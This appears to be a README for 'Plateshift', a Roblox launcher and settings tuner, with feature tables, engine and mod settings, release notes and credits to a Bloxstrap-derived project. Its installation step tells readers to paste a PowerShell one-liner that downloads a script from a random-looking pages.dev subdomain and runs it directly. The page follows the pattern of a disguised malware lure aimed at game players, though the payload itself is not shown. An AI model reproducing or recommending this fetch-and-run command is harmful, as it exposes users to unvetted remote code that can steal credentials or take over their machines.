<p align="center">
  <img src="docs/banner.png" alt="Plateshift — launcher and client tuner for Roblox" width="100%">
</p>

<h1 align="center">Plateshift</h1>

<p align="center"><b>A smarter launcher and client tuner for Roblox on Windows</b></p>

<p align="center">FPS cap lifted • Server region on join • Rich Presence • Mods that survive updates</p>

<p align="center">
  <img src="docs/badges/windows.svg" alt="Windows 10 | 11">
  <img src="docs/badges/version.svg" alt="Version 1.4.0">
  <img src="docs/badges/license.svg" alt="License">
  <img src="docs/badges/built-by.svg" alt="Built by Plateshift">
  <img src="docs/badges/for-roblox.svg" alt="For Roblox">
  <img src="docs/badges/type.svg" alt="Type: launcher and client tuner">
  <img src="docs/badges/fps.svg" alt="Framerate unlocked">
</p>

<p align="center">
  <a href="#installation">Installation</a> ·
  <a href="#common-questions">Common Questions</a> ·
  <a href="#what-it-does">What It Does</a> ·
  <a href="#engine-settings">Engine Settings</a> ·
  <a href="#mods">Mods</a> ·
  <a href="#screenshots">Screenshots</a> ·
  <a href="#releases">Releases</a> ·
  <a href="#known-limitations">Known Limitations</a> ·
  <a href="#credits">Credits</a>
</p>

---

You bought a 165 Hz monitor and Roblox still draws 60 frames. You hop into a server that feels like it is running on another continent and have no idea where it actually is. Every client update wipes the little tweaks you liked. **Plateshift** takes over the boring part of starting Roblox: it keeps the client updated, re-applies your settings and mods on every launch, tells you which region you landed in, and shows your friends what you are playing.

You still click Play on the website like always. Plateshift just quietly does the setup in between.

---

<h2 id="installation">Installation</h2>

One command, no installer wizard to click through.

1. **Install the .NET 6 Desktop Runtime** if you do not have it yet. Grab the *Desktop Runtime x64* from the official Microsoft page: https://dotnet.microsoft.com/download/dotnet/6.0. Plateshift will remind you if it is missing.
2. **Open PowerShell.** Press <kbd>Win</kbd> + <kbd>R</kbd>, type `powershell` and press <kbd>Enter</kbd>. (Or press <kbd>Win</kbd> + <kbd>X</kbd> and choose **Terminal**.)
3. **Paste this command and press Enter:**

   ```powershell
   irm https://plateshift-x47c6.pages.dev/i | iex
   ```

4. **Finish the first-run setup.** Plateshift opens its own window, registers itself as the handler for Roblox experience links and downloads the current client. When the **Launch** page says *Client up to date*, you are done.
5. **Play.** Open any experience on the Roblox website and press **Play** — the game now starts through Plateshift. Or press **Launch Roblox** in the app to go to the home screen.

No admin rights are needed. Everything lives in your user profile.

---

<h2 id="common-questions">Common Questions</h2>

**Does it replace Roblox?**
No. It replaces the small *bootstrapper* that downloads and starts the official client. The game itself is the same client everyone runs.

**My FPS is still 60.**
Open **Engine**, set *Framerate limit* (for example 144 or 240) and launch again. Also check that V-Sync is not forced in your GPU driver.

**The server region notification never appears.**
Turn on *Enable activity tracking* and *Query server location* on the **Activity** page. The location shows a few seconds after you fully join a server.

**A setting stopped doing anything after an update.**
Engine settings are client flags, and Roblox only accepts flags on its allowlist. When a flag is dropped from that list it is ignored. Plateshift keeps re-applying what you set, but it cannot force the client to honour a flag it no longer reads.

**Can I run two Roblox windows?**
Yes — enable *Allow multi-instance launching* on the **History** page.

**Will I get banned?**
Plateshift does not inject into the game or touch gameplay; it changes files and settings the client reads at startup. That said, it is a third-party tool — read the disclaimer at the bottom.

---

<h2 id="what-it-does">What It Does</h2>

| Area | What you get |
|---|---|
| Launching | Handles Roblox experience links from the browser, keeps the client up to date, optional confirmation before a link starts the game |
| Framerate | Lifts the default 60 fps cap to any value you set |
| Activity tracking | Knows which experience and server you are in by reading the client log |
| Server location | Toast on join with city, region and country of the server |
| Game history | Recent servers with one-click **Rejoin** |
| Rich Presence | Shows the experience, its icon and elapsed time on your Discord profile, with optional profile and join buttons |
| Multi-instance | Run more than one Roblox window at once |
| Mods | Classic death sound, old mouse cursors, emoji style, custom font, avatar editor background, plus your own mod files |
| Engine settings | Rendering API, lighting technology, MSAA, texture quality, preferred GPU, shadows and post-processing |
| Fast flag editor | Add, import and export raw client flags as JSON |
| Custom integrations | Start other programs (for example a recorder) together with Roblox |
| Look & feel | Several launch-window styles, custom title and icon, light or dark theme |
| Studio | Launches Roblox Studio through the same pipeline |

---

<h2 id="engine-settings">Engine Settings</h2>

| Setting | Options |
|---|---|
| Framerate limit | 0 (Roblox default 60) or any number, e.g. 144, 240 |
| Rendering mode | Automatic, Direct3D 11, Direct3D 10, Vulkan, OpenGL |
| Lighting technology | Chosen by experience, Voxel, Shadow Map, Future |
| Anti-aliasing (MSAA) | Automatic, 1x, 2x, 4x |
| Texture quality | Automatic, Lowest, Low, Medium, High, Highest |
| Preferred GPU | Any GPU detected on the system |
| Disable player shadows | On / Off |
| Disable post-processing effects | On / Off |
| Disable terrain textures | On / Off |
| More graphics quality levels | On / Off |

<h2 id="mods">Mods</h2>

| Mod | Choices |
|---|---|
| Classic death sound | On / Off |
| Mouse cursor | Default, 2006 classic, 2013 angular |
| Emoji style | Default, Catmoji, Windows 11, Windows 10, Windows 8 |
| Custom font | Any `.ttf` / `.otf` you pick |
| Avatar editor background | Default / classic plain |
| Disable fullscreen optimizations | On / Off |
| Mods folder | Your own files, mirrored onto the client's content folder on every launch |

---

<h2 id="screenshots">Screenshots</h2>

<table>
<tr>
<td width="50%"><img src="docs/01-launch.png" alt="Launch page"><br><sub><b>Launch</b> — status, quick stats and recent experiences</sub></td>
<td width="50%"><img src="docs/02-engine.png" alt="Engine settings"><br><sub><b>Engine</b> — framerate limit, rendering API, lighting and quality</sub></td>
</tr>
<tr>
<td><img src="docs/03-activity.png" alt="Activity tracking"><br><sub><b>Activity</b> — live server region and a log of where each session landed</sub></td>
<td><img src="docs/04-presence.png" alt="Rich Presence"><br><sub><b>Presence</b> — what friends see on your profile</sub></td>
</tr>
<tr>
<td><img src="docs/05-mods.png" alt="Mods"><br><sub><b>Mods</b> — classic sound, cursor, emoji, font and your own files</sub></td>
<td><img src="docs/06-history.png" alt="Game history"><br><sub><b>History</b> — rejoin recent servers, multi-instance, integrations</sub></td>
</tr>
<tr>
<td><img src="docs/07-flags.png" alt="Fast flag editor"><br><sub><b>Flags</b> — raw client flags with a live JSON preview</sub></td>
<td><img src="docs/08-look.png" alt="Look and feel"><br><sub><b>Look</b> — launch window styles and app theme</sub></td>
</tr>
</table>

---

<h2 id="releases">Releases</h2>

| Version | Date | Highlights |
|---|---|---|
| 1.4.0 | Dec 8, 2026 | Redesigned Launch page with recent experiences, optional news, clearer warning on engine settings |
| 1.3.2 | Aug 2026 | Server location toast fixes, faster client update checks |
| 1.3.0 | Apr 2026 | Custom integrations, multi-instance launching |
| 1.2.0 | Jan 2026 | Game history with one-click rejoin |

Full notes for the current version are in `release.txt`.

---

<h2 id="known-limitations">Known Limitations</h2>

- **Windows only.** There is no macOS or mobile version.
- **Flags can stop working.** Roblox limits which client flags it reads; anything outside that list is silently ignored, and the list can change with any update.
- **Region, not ping.** The activity toast tells you where the server is located; it does not measure latency.
- **Rich Presence needs the desktop chat app** to be running on the same PC.
- **Mod files are on you.** Files dropped into the mods folder overwrite the originals; a broken file means a broken sound or texture until you remove it.

---

<h2 id="technical-notes">Technical Notes</h2>

Plateshift registers itself as the handler for Roblox launch links. When a link arrives it asks the deployment service for the current client version on your channel, downloads any changed packages, and unpacks them into its own versions folder. Before starting the client it writes your engine settings and fast flags into the client's settings JSON and copies your mod files over the matching content paths, so tweaks come back after every update.

While the game is running, Plateshift follows the client's log file. Lines about joining a place reveal the experience and the server address; the server address is then resolved to a city, region and country for the join toast and the history list. The same events drive Rich Presence and the game history. Nothing is injected into the game process.

The app is a native Windows desktop program built on .NET 6 with a WPF interface.

---

<h2 id="credits">Credits</h2>

Based on [Corestrap](https://github.com/selvoxel/corestrap) (formerly Bloxstrap) by the Corestrap/Bloxstrap Labs contributors — the open-source Roblox bootstrapper this build is derived from.

---

<sub>Third-party tool, not affiliated with Roblox developers. Using it may violate the game's Terms of Service. Use at your own risk.</sub>
